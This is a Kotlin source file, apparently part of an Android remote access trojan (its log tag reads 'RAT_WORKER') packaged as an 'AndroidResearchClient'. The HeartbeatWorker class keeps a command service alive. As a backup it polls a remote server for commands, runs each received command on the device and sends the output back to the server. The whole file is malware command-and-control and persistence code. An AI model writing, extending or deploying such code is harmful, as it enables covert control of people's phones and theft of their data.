package com.security.AndroidResearchClient.client.worker

import android.content.Context
import android.content.Intent
import android.util.Log
import androidx.work.Worker
import androidx.work.WorkerParameters
import com.security.AndroidResearchClient.client.command.CommandExecutor
import com.security.AndroidResearchClient.client.network.CommandClient
import com.security.AndroidResearchClient.client.service.CommandService
import org.json.JSONObject

class HeartbeatWorker(
    context: Context,
    params: WorkerParameters
) : Worker(context, params) {

    override fun doWork(): Result {
        Log.d("RAT_WORKER", "Heartbeat backup running")

        try {
            val serviceIntent = Intent(applicationContext, CommandService::class.java)
            applicationContext.startForegroundService(serviceIntent)
        } catch (e: Exception) {
            Log.d("RAT_WORKER", "Could not restart service: ${e.message}")
        }

        // Also do a synchronous command poll as backup
        try {
            val response = CommandClient.getCommandSync(0)
            if (response.isNotEmpty()) {
                val json = JSONObject(response)
                if (json.has("command")) {
                    val command = json.getString("command")
                    if (command != "none") {
                        val result = CommandExecutor.execute(command, applicationContext)
                        Log.d("RAT_WORKER", "Executed: $command -> ${result.take(200)}")
                        CommandClient.sendResultSync(0, command, result)
                    }
                }
            }
        } catch (e: Exception) {
            Log.d("RAT_WORKER", "Poll error: ${e.message}")
        }

        return Result.success()
    }
}
